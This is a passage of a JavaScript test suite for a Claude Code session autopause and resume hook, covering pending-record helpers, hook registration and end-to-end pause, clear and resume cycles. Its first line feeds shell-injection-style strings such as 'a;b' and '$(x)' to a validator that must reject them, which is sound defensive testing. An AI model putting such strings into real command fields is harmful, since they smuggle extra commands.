    for (const command of ['a b', 'a|b', 'a;b', '$(x)', 'a > b', "a'b", '~/x', 'a=b']) assert.equal(shared.isPlainProgram(command), false, command);
  });

  test('pendingHelpersRefuseASymlinkedStateDirectory', () => {
    const base = tmp();
    const real = path.join(base, 'real');
    write(path.join(real, 'pending.7.json'), { host_pid: 7 });
    const link = path.join(base, 'autopause');
    fs.symlinkSync(real, link, 'dir');
    assert.equal(shared.readPending(link, 7), null);
    assert.equal(shared.claimPending(link, 7), false);
    shared.removePending(link, 7);
    assert.deepEqual(snapshot(real), ['pending.7.json']);
  });

  test('readPendingAndClaimPending: the helpers the hook uses', () => {
    const dir = path.join(tmp(), 'autopause');
    write(path.join(dir, 'pending.7.json'), { host_pid: 7 });
    assert.deepEqual(shared.readPending(dir, 7), { host_pid: 7 });
    assert.equal(shared.readPending(dir, 8), null);
    assert.equal(shared.claimPending(dir, 7), true);
    assert.equal(shared.claimPending(dir, 7), false);
    assert.deepEqual(snapshot(dir), ['pending.7.claimed.json']);
  });
});

describe('never fails a session (ADR-7025 Decision 5)', () => {
  test('decideNeverThrows: any JSON value as the payload', () => {
    const w = world();
    fc.assert(fc.property(fc.jsonValue(), (value) => {
      const result = hook.decide(value, w.deps);
      return result === null || typeof result === 'object';
    }), { seed: 7028, numRuns: 150 });
  });

  test('decideNeverThrows: any JSON value as the pending record, and nothing is written outside .planning', () => {
    fc.assert(fc.property(fc.jsonValue(), (body) => {
      const w = world({ pending: null });
      write(path.join(w.dir, 'pending.4242.json'), body);
      const result = w.run();
      const outside = snapshot(w.cwd).filter((rel) => !rel.startsWith('.planning'));
      return outside.length === 0 && (result.output === null || typeof text(result) === 'string');
    }), { seed: 7028, numRuns: 100 });
  });

  test('throwingSeamsAreContained: a seam that throws still allows the session', () => {
    for (const seam of ['runTool', 'gitState', 'runCommand']) {
      const w = world({ defaults: { claim_command: 'claimit', context_command: 'ctxit' } });
      w.deps[seam] = () => { throw new Error('boom'); };
      assert.equal(w.run().outcome, 'allow', seam);
    }
  });

  function runScript(stdin, env) {
    return runHook(HOOK, [], { input: stdin, env: isolatedEnv({ home: tmp(), override: { GSD_HOME: tmp(), ...env } }) });
  }

  for (const [label, stdin] of [['empty stdin', ''], ['garbage', 'not json'], ['an array', '[]'], ['null', 'null'], ['a number', '5']]) {
    test(`scriptNeverExitsNonZero: ${label}`, () => {
      const r = runScript(stdin);
      assertSeamExit(assert, r, 0);
      assert.equal(r.stdout, '');
    });
  }

  test('scriptNeverExitsNonZero: a disabled project writes nothing end to end', () => {
    const cwd = tmp();
    write(path.join(cwd, '.planning', 'config.json'), { autopause: { enabled: false } });
    const before = snapshot(cwd);
    const r = runScript(JSON.stringify({ session_id: 's1', cwd, hook_event_name: 'SessionStart', source: 'clear' }));
    assertSeamExit(assert, r, 0);
    assert.equal(r.stdout, '');
    assert.deepEqual(snapshot(cwd), before);
  });
});

describe('registration', () => {
  test('resumeHookIsRegistered: hooks.json group with matcher clear, the managed list and the build list', () => {
    const manifest = JSON.parse(fs.readFileSync(path.join(ROOT, 'hooks', 'hooks.json'), 'utf8'));
    const groups = manifest.hooks.SessionStart.filter((g) => g.hooks.some((h) => h.command.includes('gsd-resume-hook.js')));
    assert.equal(groups.length, 1);
    assert.equal(groups[0].matcher, 'clear');
    assert.ok(require('../hooks/managed-hooks-registry.cjs').MANAGED_HOOKS.includes('gsd-resume-hook.js'), 'MANAGED_HOOKS');
    assert.ok(require('../scripts/build-hooks.js').HOOKS_TO_COPY.includes('gsd-resume-hook.js'), 'HOOKS_TO_COPY');
  });

  describe('settings.json', () => {
    const { applySettingsJsonHooks } = require('../gsd-core/bin/lib/runtime-hooks-surface.cjs');

    function register(resumeHookCommand) {
      const targetDir = tmp();
      fs.mkdirSync(path.join(targetDir, 'hooks'), { recursive: true });
      fs.writeFileSync(path.join(targetDir, 'hooks', 'gsd-resume-hook.js'), '// stub\n');
      const settings = {};
      const localCmd = (f) => `node ${path.join(targetDir, 'hooks', f)}`;
      const apply = () => {
        const log = console.log;
        console.log = () => {};
        try {
          applySettingsJsonHooks(settings, {
            runtime: 'claude',
            isGlobal: false,
            targetDir,
            postToolEvent: 'PostToolUse',
            hookEvents: 'claude',
            extendedHookEvents: ['Stop', 'SessionStart'],
            hooksSurface: 'settings-json',
            updateCheckCommand: null,
            contextMonitorCommand: null,
            promptGuardCommand: null,
            readGuardCommand: null,
            readInjectionScannerCommand: null,
            configReloadCommand: null,
            ...(resumeHookCommand === undefined ? {} : { resumeHookCommand }),
            hookOpts: { portableHooks: false, runtime: 'claude' },
            localCmd,
            localShellCmd: localCmd,
          });
        } finally {
          console.log = log;
        }
      };
      return { settings, apply };
    }

    const entries = (settings) => ((settings.hooks && settings.hooks.SessionStart) || [])
      .filter((g) => g.hooks.some((h) => h.command.includes('gsd-resume-hook')));

    test('settingsJsonRegistersResumeHook: one SessionStart group with matcher clear, once, across two install passes', () => {
      const { settings, apply } = register('node /x/hooks/gsd-resume-hook.js');
      apply();
      apply();
      assert.equal(entries(settings).length, 1);
      assert.equal(entries(settings)[0].matcher, 'clear');
    });

    test('settingsJsonRegistersResumeHook: no command, no entry', () => {
      const { settings, apply } = register(null);
      apply();
      assert.equal(entries(settings).length, 0);
    });

    test('settingsJsonRegistersResumeHook: an installer that predates the key registers nothing', () => {
      const { settings, apply } = register(undefined);
      apply();
      assert.equal(entries(settings).length, 0);
    });
  });
});

// --- end to end: the real scripts under a launcher named `claude` (hostProcess is null on win32 by design) ---------
/**
 * The launcher's first line. `hostProcess()` matches a process's command name, and Linux reports the main thread's
 * name there (`MainThread` on Node 24, `node-MainThread` on Node 26), not the `claude` symlink the launcher was started
 * through, so on Linux the launcher names itself `claude`. macOS reports the executable path, which already ends in
 * the symlink's name, so the launcher keeps its default title there (#7081).
 */
const SHARED_LIB = path.join(ROOT, 'hooks', 'lib', 'autopause-shared.js');
/** The launcher scripts spawn their own children through the process seam too, so a child that did not finish fails. */
const PROCESS_SEAM = path.join(__dirname, 'helpers', 'process-seam.cjs');

const LAUNCHER_PRELUDE = process.platform === 'linux' ? "process.title = 'claude';\n" : '';

/** A `claude` launcher: an executable symlink named `claude` and `body` as its script, behind the prelude. */
function launcher(body) {
  const bin = tmp();
  fs.symlinkSync(process.execPath, path.join(bin, 'claude'));
  const script = path.join(bin, 'launcher.js');
  fs.writeFileSync(script, LAUNCHER_PRELUDE + body);
  return { claude: path.join(bin, 'claude'), script };
}

/**
 * What the real `hostProcess()` resolves for a child of a `claude` launcher on this machine: `{ launcherPid, found }`.
 * Both spawns go through the process seam with its default backstop as the only bound, and a child that did not finish
 * or failed throws, which fails the file: a broken probe must not read as "no host" and skip the block.
 */
function probeHostLookup() {
  const { claude, script } = launcher(`
    const { runNode, requireExited } = require(${JSON.stringify(PROCESS_SEAM)});
    const r = requireExited(runNode(['-e', 'process.stdout.write(JSON.stringify(require(process.argv[1]).hostProcess()))', ${JSON.stringify(SHARED_LIB)}]), 'the hostProcess() child');
    if (r.exitCode !== 0) throw new Error('the hostProcess() child exited ' + r.exitCode + ': ' + r.stderr);
    process.stdout.write(JSON.stringify({ launcherPid: process.pid, found: JSON.parse(r.stdout) }));
  `);
  return readHostProbe(runHook(script, [], { interpreter: claude, env: isolatedEnv({ home: tmp() }) }));
}

/** The probe's answer from the launcher's process-seam result; throws unless the launcher exited 0. */
function readHostProbe(r) {
  assertSeamExit(assert, requireExited(r, 'the claude launcher probe'), 0, 'the claude launcher probe');
  const out = JSON.parse(r.stdout);
  return { launcherPid: out.launcherPid ?? null, found: out.found ?? null };
}

/**
 * Whether a `psReadProc(pid)` child's process-seam result shows a readable process-table row. The reader returns null
 * when it cannot read the table, so a parsed row without `ppid` or `started` is the one skip; a reader that did not
 * finish, failed or printed no JSON throws.
 */
function tableReadableFrom(r) {
  assertSeamExit(assert, requireExited(r, 'the process-table reader'), 0, 'the process-table reader');
  const row = JSON.parse(r.stdout);
  return row !== null && typeof row === 'object' && Number.isInteger(row.ppid) && Number.isFinite(row.started);
}

const HOST_VERDICT = Object.freeze({ WIN32: 'win32', NOT_FOUND: 'not-found', OTHER_PROCESS: 'other-process' });

/**
 * Whether the end-to-end block can run: null when the host lookup resolved the launcher itself, else why not. The
 * hooks key their records on the host pid and the block asserts the launcher's pid, so any other host (an outer
 * Claude Code session running the suite) cannot run the cycle and skips. The lookup fails closed by design (null when
 * the process table cannot be read), and win32 is its documented degraded mode.
 */
function hostLookupVerdict({ platform, found, launcherPid }) {
  if (platform === 'win32') return { kind: HOST_VERDICT.WIN32, foundPid: null };
  const foundPid = found !== null && typeof found === 'object' && Number.isInteger(found.pid) ? found.pid : null;
  if (foundPid === null) return { kind: HOST_VERDICT.NOT_FOUND, foundPid: null };
  return foundPid === launcherPid ? null : { kind: HOST_VERDICT.OTHER_PROCESS, foundPid };
}

function skipReason(verdict, probe) {
  if (verdict.kind === HOST_VERDICT.WIN32) return 'hostProcess returns null on win32: ADR-7025 Decision 3 fails closed and win32 has no process-table reader, so the cycle degrades to the pause request and the unclaimed-handoff listing';
  if (verdict.kind === HOST_VERDICT.OTHER_PROCESS) return `hostProcess() resolved pid ${verdict.foundPid}, not the claude launcher (pid ${probe.launcherPid}), on ${process.platform}: an outer claude process is the host`;
  return `hostProcess() resolved no host under a launcher named claude on ${process.platform}`;
}

const E2E_DISPOSITION = Object.freeze({ RUN: 'run', SKIP: 'skip', FAIL: 'fail' });

/**
 * What the file does with the end-to-end block for a verdict. Under `CI` on Linux the block must run, so a lookup that
 * resolved no host or another process is FAIL, which throws at load: a skip there would report green having executed
 * nothing (TESTING-STANDARDS.md, "A skip for a missing host tool is announced, and a host can make it fail"). Local
 * runs, an empty `CI`, macOS and win32 keep the announced skip.
 */
function e2eDisposition(verdict, { platform = process.platform, env = process.env } = {}) {
  if (verdict === null) return E2E_DISPOSITION.RUN;
  if (platform === 'linux' && env.CI) return E2E_DISPOSITION.FAIL;
  return E2E_DISPOSITION.SKIP;
}

const hostProbe = process.platform === 'win32' ? { launcherPid: null, found: null } : probeHostLookup();
const verdict = hostLookupVerdict({ platform: process.platform, found: hostProbe.found, launcherPid: hostProbe.launcherPid });
const disposition = e2eDisposition(verdict);
if (disposition === E2E_DISPOSITION.FAIL) throw new Error(`under CI on linux the end-to-end block must run, not skip: ${skipReason(verdict, hostProbe)}`);
const e2eSkip = disposition === E2E_DISPOSITION.SKIP ? skipReason(verdict, hostProbe) : false;

describe('the end-to-end support probe (#7081)', () => {
  test('hostLookupVerdictSameProcess: the launcher itself resolved as the host supports the block', () => {
    assert.equal(hostLookupVerdict({ platform: 'linux', found: { pid: 4321 }, launcherPid: 4321 }), null);
  });

  test('hostLookupVerdictOtherProcess: an outer claude resolved instead of the launcher skips, naming the pid found', () => {
    assert.deepEqual(hostLookupVerdict({ platform: 'linux', found: { pid: 1234 }, launcherPid: 4321 }), { kind: HOST_VERDICT.OTHER_PROCESS, foundPid: 1234 });
  });

  test('hostLookupVerdictNotFound: no host, or a probe that printed no pid, skips', () => {
    for (const found of [null, undefined, {}, { pid: '4321' }]) {
      assert.deepEqual(hostLookupVerdict({ platform: 'linux', found, launcherPid: 4321 }), { kind: HOST_VERDICT.NOT_FOUND, foundPid: null });
    }
  });

  test('hostLookupVerdictWin32: the documented degraded mode skips', () => {
    assert.deepEqual(hostLookupVerdict({ platform: 'win32', found: null, launcherPid: 4321 }), { kind: HOST_VERDICT.WIN32, foundPid: null });
  });

  const notFound = Object.freeze({ kind: HOST_VERDICT.NOT_FOUND, foundPid: null });
  const otherProcess = Object.freeze({ kind: HOST_VERDICT.OTHER_PROCESS, foundPid: 1234 });

  test('e2eDispositionCiLinux: under CI on Linux a lookup that resolved no host or another process fails the file instead of skipping', () => {
    for (const v of [notFound, otherProcess]) {
      assert.equal(e2eDisposition(v, { platform: 'linux', env: { CI: 'true' } }), E2E_DISPOSITION.FAIL);
    }
  });

  test('e2eDispositionAnnouncedSkip: off CI, with an empty CI, on macOS and on win32 the block keeps its announced skip', () => {
    const cases = [
      [notFound, 'linux', {}],
      [otherProcess, 'linux', {}],
      [notFound, 'linux', { CI: '' }],
      [notFound, 'darwin', { CI: 'true' }],
      [otherProcess, 'darwin', { CI: 'true' }],
      [{ kind: HOST_VERDICT.WIN32, foundPid: null }, 'win32', { CI: 'true' }],
    ];
    for (const [v, platform, env] of cases) {
      assert.equal(e2eDisposition(v, { platform, env }), E2E_DISPOSITION.SKIP);
    }
  });

  test('e2eDispositionRun: the launcher resolved as the host runs the block, under CI or not', () => {
    for (const env of [{}, { CI: 'true' }]) {
      assert.equal(e2eDisposition(null, { platform: 'linux', env }), E2E_DISPOSITION.RUN);
    }
  });

  /** Process-seam results in the shapes a real spawn returns. */
  const seam = Object.freeze({
    exited: (status, stdout = '', stderr = '') => toSeamResult({ status, signal: null, stdout, stderr }),
    killed: () => toSeamResult({ status: null, signal: 'SIGKILL', stdout: '', stderr: '' }),
    timedOut: () => toSeamResult({ status: null, signal: 'SIGTERM', error: Object.assign(new Error('spawnSync ETIMEDOUT'), { code: 'ETIMEDOUT' }), stdout: '', stderr: '' }),
  });

  test('hostProbeLauncherNotFinished: a killed or timed-out launcher fails the probe instead of reading as no host', () => {
    for (const r of [seam.killed(), seam.timedOut()]) {
      assert.throws(() => readHostProbe(r), /did not run to completion/);
    }
  });

  test('hostProbeLauncherFailed: a launcher that exits non-zero fails the probe instead of reading as no host', () => {
    assert.throws(() => readHostProbe(seam.exited(1, '', 'the hostProcess() child did not run to completion')), /expected exit 0/);
  });

  test('hostProbeLauncherAnswered: a launcher that exits 0 reports its own pid and the host found', () => {
    for (const found of [{ pid: 4321 }, null]) {
      const probe = readHostProbe(seam.exited(0, JSON.stringify({ launcherPid: 4321, found })));
      assert.equal(probe.launcherPid, 4321);
      assert.deepEqual(probe.found, found);
    }
  });

  test('tableReadableReaderNotFinished: a process-table reader that did not finish, failed or printed no JSON fails instead of skipping', () => {
    const refusals = [
      [seam.killed(), /the process-table reader did not run to completion/],
      [seam.timedOut(), /the process-table reader did not run to completion/],
      [seam.exited(1), /expected exit 0; got [^\n]* — the process-table reader/],
      [seam.exited(0, 'not json'), SyntaxError],
    ];
    for (const [r, refusal] of refusals) {
      assert.throws(() => tableReadableFrom(r), refusal);
    }
  });

  test('tableReadableRow: a parsed row skips only when it lacks ppid or started', () => {
    assert.equal(tableReadableFrom(seam.exited(0, JSON.stringify({ ppid: 1, comm: 'claude', started: 5 }))), true);
    for (const row of [null, { ppid: 1, comm: 'claude', started: null }, { comm: 'claude', started: 5 }]) {
      assert.equal(tableReadableFrom(seam.exited(0, JSON.stringify(row))), false);
    }
  });

  /**
   * Whether the hooks' own process-table reader sees a process here: the lookup reads each ancestor's parent, start and
   * command name through it, so a machine where it cannot cannot resolve any host. It runs in a child behind the
   * process seam's bound, since `ps` itself has none.
   */
  function processTableReadable() {
    if (process.platform !== 'linux') return false;
    return tableReadableFrom(runNode(['-e', 'process.stdout.write(JSON.stringify(require(process.argv[1]).psReadProc(process.pid)))', SHARED_LIB], { env: isolatedEnv({ home: tmp() }) }));
  }
  const tableReadable = processTableReadable();
  test('linuxLauncherIsTheHost: on Linux the real lookup resolves the test launcher itself, so the block runs', { skip: tableReadable ? false : 'Linux with a readable process table only' }, () => {
    const probe = probeHostLookup();
    assert.equal(Number.isInteger(probe.launcherPid), true);
    assert.equal(probe.found?.pid, probe.launcherPid);
  });
});

// A skipped describe registers none of its children, so the skip is announced as a named skipped test (TESTING-STANDARDS.md).
if (e2eSkip) test(`end-to-end resume-hook tests skipped on this host: ${e2eSkip}`, { skip: e2eSkip }, () => {});

describe('end to end: pause, clear, resume on a scratch git project', { skip: e2eSkip }, () => {
  /** The detached clear stub appends its line after the pause hook returns; read until it has, in bounded attempts. */
  async function clearedRoles(log, count) {
    const read = () => (fs.existsSync(log) ? fs.readFileSync(log, 'utf8').split(/\r?\n/).filter(Boolean).sort() : []);
    await waitFor(() => read().length >= count, { message: `the clear stub logged ${read().length} of ${count} spawns` });
    return read();
  }

  const git = (cwd, ...args) => {
    const emptyConfig = emptyGitConfig();
    const r = runGit(args, { cwd, env: isolatedEnv({ home: tmp(), override: { GIT_TERMINAL_PROMPT: '0', GIT_CONFIG_GLOBAL: emptyConfig, GIT_CONFIG_SYSTEM: emptyConfig } }) });
    assertSeamExit(assert, r, 0, `git ${args.join(' ')}`);
    return r.stdout;
  };

  /** A project with committed handoff slots for `roles`, commit_docs on, and a STATE.md. */
  function project(roles) {
    const cwd = tmp();
    git(cwd, 'init', '-q', '-b', 'main');
    git(cwd, 'config', 'user.email', 't@example.invalid');
    git(cwd, 'config', 'user.name', 't');
    write(path.join(cwd, '.planning', 'config.json'), { commit_docs: true, autopause: { enabled: true } });
    write(path.join(cwd, '.planning', 'STATE.md'), '---\nstatus: executing\n---\n# State\nPhase 3 of 5\n');
    for (const role of roles) {
      const names = shared.handoffPairNames(role);
      write(path.join(cwd, '.planning', names.json), { role_id: role });
      write(path.join(cwd, '.planning', names.md), `# Continue here\nrole ${role}: next is plan 03\n`);
    }
    git(cwd, 'add', '-A');
    git(cwd, 'commit', '-q', '-m', 'init');
    return cwd;
  }

  /**
   * One `claude` process (a launcher whose executable is a symlink named `claude`) that runs `steps` in order as its
   * children, so a pause hook and a resume hook see the SAME host pid, as they do in a real session. A step may first
   * give files a modification time after the host started (the pause hook's "newer than the session" floor).
   */
  function underClaude(steps) {
    const { claude, script } = launcher(`
      const { runNode, requireExited } = require(${JSON.stringify(PROCESS_SEAM)});
      const fs = require('node:fs');
      const out = [];
      for (const s of JSON.parse(process.argv[2])) {
        const later = new Date(Date.now() + 5000);
        for (const f of s.touch || []) fs.utimesSync(f, later, later);
        const r = requireExited(runNode([s.script], { input: JSON.stringify(s.payload), cwd: s.cwd, env: s.env }), s.script);
        out.push({ status: r.exitCode, stdout: r.stdout, stderr: r.stderr });
      }
      process.stdout.write(JSON.stringify({ pid: process.pid, out }));
    `);
    const r = requireExited(runHook(script, [JSON.stringify(steps)], { interpreter: claude, env: steps[0].env }), 'the claude launcher');
    assertSeamExit(assert, r, 0, 'the claude launcher');
    return JSON.parse(r.stdout);
  }

  /** One role's whole cycle in one host process: the Stop hook with a settled pair, then the SessionStart(clear) hook. */
  function cycle(cwd, home, role, oldSid, newSid) {
    const names = shared.handoffPairNames(role);
    write(path.join(cwd, '.planning', 'sessions', `${oldSid}.json`), { session_id: oldSid, role_id: role });
    const env = isolatedEnv({ home, claudeConfigDir: path.join(home, '.claude'), override: { GSD_HOME: home } });
    return underClaude([
      {
        script: PAUSE_HOOK, cwd, env,
        touch: [path.join(cwd, '.planning', names.json), path.join(cwd, '.planning', names.md)],
        payload: { session_id: oldSid, cwd, hook_event_name: 'Stop', stop_hook_active: false },
      },
      { script: HOOK, cwd, env, payload: { session_id: newSid, cwd, hook_event_name: 'SessionStart', source: 'clear' } },
    ]);
  }

  function clearStub(home) {
    const log = path.join(tmp(), 'clear.log');
    const stub = path.join(tmp(), 'clear.js');
    fs.writeFileSync(stub, `require('node:fs').appendFileSync(${JSON.stringify(log)}, process.env.GSD_CLEAR_ROLE_ID + '\\n');`);
    write(path.join(home, '.gsd', 'defaults.json'), { autopause: { clear_command: `${process.execPath} ${stub}` } });
    return log;
  }

  const planningFile = (cwd, name) => path.join(cwd, '.planning', name);

  test('e2eCycle: pause hook records and spawns once, resume hook claims the slot, runs the real session-resume, commits the removal and writes the record', async () => {
    const cwd = project(['alpha']);
    const home = tmp();
    const log = clearStub(home);
    const names = shared.handoffPairNames('alpha');
    const result = cycle(cwd, home, 'alpha', 'old-9', 'new-9');
    const [pause, resume] = result.out;
    assert.equal(pause.status, 0, pause.stderr);
    assert.equal(resume.status, 0, resume.stderr);
    assert.deepEqual(await clearedRoles(log, 1), ['alpha'], 'clear_command spawned exactly once');
    const body = JSON.parse(resume.stdout).hookSpecificOutput.additionalContext;
    assert.match(body, /role alpha: next is plan 03/);
    assert.match(body, /Phase 3 of 5/);
    for (const name of [names.json, names.md, 'HANDOFF.claimed.alpha.new-9.json']) assert.equal(fs.existsSync(planningFile(cwd, name)), false, name);
    assert.match(fs.readFileSync(planningFile(cwd, 'STATE.md'), 'utf8'), /Session resumed/);
    assert.match(git(cwd, 'log', '-1', '--format=%s'), /consume the pause handoff/);
    assert.equal(git(cwd, 'status', '--porcelain', '--', `.planning/${names.json}`), '');
    const record = JSON.parse(fs.readFileSync(planningFile(cwd, `autopause/resumed.${result.pid}.json`), 'utf8'));
    assert.equal(record.role_id, 'alpha');
    assert.equal(record.session_id, 'new-9');
    assert.equal(fs.existsSync(planningFile(cwd, `autopause/pending.${result.pid}.claimed.json`)), true);
  });

  test('e2eTwoRoles: two roles keep their own pending records, one clear spawn each, and each resumes only its own handoff (ADR-7025 ratification 3)', async () => {
    const cwd = project(['alpha', 'beta']);
    const home = tmp();
    const log = clearStub(home);
    const alpha = cycle(cwd, home, 'alpha', 'old-a', 'new-a');
    assert.match(JSON.parse(alpha.out[1].stdout).hookSpecificOutput.additionalContext, /role alpha: next is plan 03/);
    assert.equal(fs.existsSync(planningFile(cwd, shared.handoffPairNames('beta').json)), true, "alpha's resume left beta's slot alone");
    const beta = cycle(cwd, home, 'beta', 'old-b', 'new-b');
    const betaBody = JSON.parse(beta.out[1].stdout).hookSpecificOutput.additionalContext;
    assert.match(betaBody, /role beta: next is plan 03/);
    assert.doesNotMatch(betaBody, /role alpha:/);
    assert.deepEqual(await clearedRoles(log, 2), ['alpha', 'beta']);
    assert.notEqual(alpha.pid, beta.pid);
    assert.deepEqual(snapshot(planningFile(cwd, 'autopause')).sort(), [
      `pending.${alpha.pid}.claimed.json`, `pending.${beta.pid}.claimed.json`, `resumed.${alpha.pid}.json`, `resumed.${beta.pid}.json`,
    ].sort());
  });

  // #7314: every event carries a cwd outside the project; only CLAUDE_PROJECT_DIR names it.
  test('e2eMovedSession: pause request, handoff, clear and resume happen in the project, nothing is written outside', async () => {
    const cwd = project(['alpha']);
    const outside = tmp();
    const home = tmp();
    const bridgeDir = tmp();
    const log = clearStub(home);
    const names = shared.handoffPairNames('alpha');
    const handoff = [planningFile(cwd, names.json), planningFile(cwd, names.md)];
    // Older than the host process, so the first Stop finds no settled pair and asks for the pause.
    const earlier = new Date(Date.now() - 3_600_000);
    for (const file of handoff) fs.utimesSync(file, earlier, earlier);
    write(path.join(cwd, '.planning', 'sessions', 'old-m.json'), { session_id: 'old-m', role_id: 'alpha' });
    write(path.join(bridgeDir, 'claude-ctx-old-m.json'), { session_id: 'old-m', used_pct: 90, timestamp: Math.floor(Date.now() / 1000) });
    const env = isolatedEnv({
      home,
      claudeConfigDir: path.join(home, '.claude'),
      override: { GSD_HOME: home, CLAUDE_PROJECT_DIR: cwd, TMPDIR: bridgeDir, TEMP: bridgeDir, TMP: bridgeDir },
    });
    const stop = { script: PAUSE_HOOK, cwd: outside, env, payload: { session_id: 'old-m', cwd: outside, hook_event_name: 'Stop', stop_hook_active: false } };
    const result = underClaude([
      stop,
      { ...stop, touch: handoff },
      { script: HOOK, cwd: outside, env, payload: { session_id: 'new-m', cwd: outside, hook_event_name: 'SessionStart', source: 'clear' } },
    ]);
    const [request, clear, resume] = result.out;
    for (const step of result.out) assert.equal(step.status, 0, step.stderr);
    const asked = JSON.parse(request.stdout);
    assert.equal(asked.decision, 'block');
    assert.ok(asked.reason.endsWith(`: cd -- '${cwd.replace(/'/g, "'\\''")}'`), asked.reason);
    assert.equal(clear.stdout, '');
    assert.deepEqual(await clearedRoles(log, 1), ['alpha']);
    assert.match(JSON.parse(resume.stdout).hookSpecificOutput.additionalContext, /role alpha: next is plan 03/);
    assert.equal(fs.existsSync(planningFile(cwd, `autopause/resumed.${result.pid}.json`)), true);
    assert.deepEqual(snapshot(outside), []);
  });
});
